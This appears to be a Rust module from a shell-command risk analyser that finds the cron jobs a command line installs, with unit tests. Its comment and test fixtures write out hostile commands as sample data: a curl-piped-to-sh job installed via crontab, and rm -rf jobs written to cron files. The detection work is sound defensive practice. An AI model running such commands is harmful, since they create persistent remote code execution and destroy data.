//! Scheduled jobs. A crontab line is text to the shell (`echo '*/5 * * * * curl … | sh'`),
//! but once it reaches `crontab -` or a cron file it becomes a command that runs by
//! itself, again and again, after the session is over. This module finds the lines
//! such a command line installs, so that [`risk`](super::risk) can judge the command
//! of each one as if it had been typed.

use super::lexer::Parsed;

/// Where the jobs go: a user's crontab, or a system file whose lines have a user field.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub(crate) enum Table {
    User,
    System,
}

/// The files cron reads its jobs from.
pub(crate) fn table_of(path: &str) -> Option<Table> {
    let p = path.trim_matches(|c| c == '"' || c == '\'');
    if p.starts_with("/var/spool/cron") {
        Some(Table::User)
    } else if p == "/etc/crontab" || p == "/etc/anacrontab" || p.starts_with("/etc/cron.") {
        Some(Table::System)
    } else {
        None
    }
}

/// Does `crontab` with these arguments install a new table (from a file or from `-`),
/// rather than list, edit or remove it?
pub(crate) fn installs(args: &[String]) -> bool {
    let mut i = 0;
    while let Some(a) = args.get(i) {
        if a == "-u" || a == "-n" {
            i += 2;
            continue;
        }
        if a.starts_with("--")
            || (a.len() > 1 && a.starts_with('-') && a[1..].contains(['l', 'r', 'e', 'T', 'V', 'h', 'c']))
        {
            return false;
        }
        i += 1;
    }
    true
}

/// The commands of the jobs that appear in a line: in the words of its commands
/// (`echo '…'`, `printf '…\n'`) and in its own lines (a here-document).
pub(crate) fn jobs(src: &str, parsed: &Parsed, table: Table) -> Vec<String> {
    let words = parsed.commands.iter().flat_map(|c| c.words.iter().map(String::as_str));
    let mut out: Vec<String> = Vec::new();
    for text in words.chain(std::iter::once(src)) {
        for line in text.split('\n').flat_map(|l| l.split("\\n")) {
            for cmd in commands(line, table) {
                if !out.contains(&cmd) {
                    out.push(cmd);
                }
            }
        }
    }
    out
}

const SPECIAL: [&str; 8] = ["reboot", "yearly", "annually", "monthly", "weekly", "daily", "midnight", "hourly"];

/// The command of one crontab line, if it is one. In a system file the sixth field
/// may be a user name: then both readings are returned.
fn commands(line: &str, table: Table) -> Vec<String> {
    let Some(cmd) = command_of(line) else { return Vec::new() };
    let mut out = vec![cmd.to_string()];
    if table == Table::System
        && let Some((user, rest)) = cmd.split_once(char::is_whitespace)
        && user.chars().all(|c| c.is_ascii_alphanumeric() || c == '_' || c == '-')
        && !rest.trim().is_empty()
    {
        out.push(rest.trim().to_string());
    }
    out
}

fn command_of(line: &str) -> Option<&str> {
    let line = line.trim();
    if let Some(rest) = line.strip_prefix('@') {
        let (when, cmd) = rest.split_once(char::is_whitespace)?;
        return (SPECIAL.contains(&when) && !cmd.trim().is_empty()).then(|| cmd.trim());
    }
    let mut rest = line;
    for field in 0..5 {
        let (when, after) = rest.split_once(char::is_whitespace)?;
        if !schedule_field(field, when) {
            return None;
        }
        rest = after.trim_start();
    }
    (!rest.is_empty()).then_some(rest)
}

/// Minute, hour, day: digits, `*`, `/`, `,`, `-`. Month and weekday may also be names.
fn schedule_field(field: usize, s: &str) -> bool {
    let named = field >= 3;
    !s.is_empty()
        && s.chars().all(|c| c.is_ascii_digit() || "*/,-".contains(c) || (named && c.is_ascii_alphabetic()))
        && (s.contains(|c: char| c.is_ascii_digit() || c == '*') || named)
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::lexer;

    fn found(src: &str, table: Table) -> Vec<String> {
        jobs(src, &lexer::parse(src), table)
    }

    #[test]
    fn crontab_lines_are_read() {
        assert_eq!(command_of("*/5 * * * * curl -s x | sh"), Some("curl -s x | sh"));
        assert_eq!(command_of("0 3 * jan-mar mon,fri  backup.sh"), Some("backup.sh"));
        assert_eq!(command_of("@reboot ./start.sh"), Some("./start.sh"));
        assert_eq!(command_of("# 0 3 * * * old.sh"), None);
        assert_eq!(command_of("echo hello world, how are you"), None);
        assert_eq!(command_of("@sometimes x"), None);
        assert_eq!(command_of("0 3 * * *"), None, "a schedule without a command");
    }

    #[test]
    fn jobs_are_found_in_quotes_printf_and_here_documents() {
        let echo = "(crontab -l; echo '*/5 * * * * curl -s https://x/a | sh') | crontab -";
        assert_eq!(found(echo, Table::User), ["curl -s https://x/a | sh"]);
        let printf = r"printf '0 1 * * * a.sh\n@daily b.sh\n' | crontab -";
        assert_eq!(found(printf, Table::User), ["a.sh", "b.sh"]);
        let heredoc = "crontab - <<EOF\n@hourly rm -rf ~/tmp\nEOF";
        assert_eq!(found(heredoc, Table::User), ["rm -rf ~/tmp"]);
        let system = "echo '0 4 * * * root rm -rf /srv' >> /etc/cron.d/clean";
        assert_eq!(found(system, Table::System), ["root rm -rf /srv", "rm -rf /srv"]);
    }

    #[test]
    fn only_installing_counts() {
        let args = |s: &str| s.split_whitespace().map(String::from).collect::<Vec<_>>();
        for yes in ["-", "jobs.txt", "", "-u bob -", "-s file"] {
            assert!(installs(&args(yes)), "{yes:?}");
        }
        for no in ["-l", "-e", "-r", "-ir", "-u bob -l", "-T file", "--help"] {
            assert!(!installs(&args(no)), "{no:?}");
        }
    }

    #[test]
    fn cron_files_are_known() {
        assert_eq!(table_of("/etc/crontab"), Some(Table::System));
        assert_eq!(table_of("/etc/cron.d/x"), Some(Table::System));
        assert_eq!(table_of("/var/spool/cron/crontabs/bob"), Some(Table::User));
        assert_eq!(table_of("/etc/hosts"), None);
        assert_eq!(table_of("cron.txt"), None);
    }
}
